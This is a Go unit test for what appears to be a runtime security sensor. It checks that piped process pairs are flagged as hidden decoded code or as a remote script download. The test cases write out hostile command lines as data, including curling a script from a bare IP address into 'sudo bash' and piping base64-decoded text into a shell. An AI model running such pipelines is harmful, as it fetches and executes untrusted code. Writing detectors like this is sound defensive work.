package runtime

import (
	"context"
	"testing"
	"time"
)

func TestBothHalvesOfAPipeAreJudgedTogether(t *testing.T) {
	const decode, load = "base64 -d", "curl -fsSL http://203.0.113.5/a.sh"
	piped := processPlace{piped: true}
	for name, c := range map[string]struct {
		first, second string
		parents       [2]uint32
		apart         time.Duration
		place         processPlace
		want          string
	}{
		"hidden text":                  {decode, "bash", [2]uint32{50, 50}, 0, piped, "hidden_code"},
		"the shell was seen first":     {"/bin/sh", decode, [2]uint32{50, 50}, 0, processPlace{}, "hidden_code"},
		"on a slow computer":           {decode, "bash", [2]uint32{50, 50}, time.Second, piped, "hidden_code"},
		"a script from a bare address": {load, "sudo bash -s -- --yes", [2]uint32{50, 50}, 0, piped, "remote_script"},
		"another parent":               {decode, "bash", [2]uint32{50, 51}, 0, piped, ""},
		"a shell opened afterwards":    {decode, "bash", [2]uint32{50, 50}, time.Second, processPlace{}, ""},
		"a shell with its own script":  {decode, "bash build.sh", [2]uint32{50, 50}, 0, piped, ""},
		"text that is only shown":      {decode, "jq .", [2]uint32{50, 50}, 0, piped, ""},
	} {
		source := &fakeProcesses{entries: []processEntry{{50, 1, at(0), "build"}, {51, 1, at(0), "build"}}, details: map[uint32]processDetail{}}
		s, events := fakeSensor(t, source, 100)
		source.entries = append(source.entries, processEntry{60, c.parents[0], at(5), "a"}, processEntry{61, c.parents[1], at(5).Add(c.apart), "b"})
		source.details[60], source.details[61] = processDetail{commandLine: c.first}, processDetail{commandLine: c.second, place: c.place}
		s.poll(context.Background())

		cp := makeCapturingPipeline()
		w := New()
		if err := w.Start(context.Background(), nil, cp.pipeline, quietConfig()); err != nil {
			t.Fatal(err)
		}
		for _, event := range *events {
			if err := w.HandleEvent(event); err != nil {
				t.Fatal(err)
			}
		}
		_ = w.Stop()
		got := ""
		for _, a := range cp.alerts {
			if a.Type == "hidden_code" || a.Type == "remote_script" {
				got += a.Type
			}
		}
		if got != c.want {
			t.Errorf("%s: got %q, want %q", name, got, c.want)
		}
	}
}
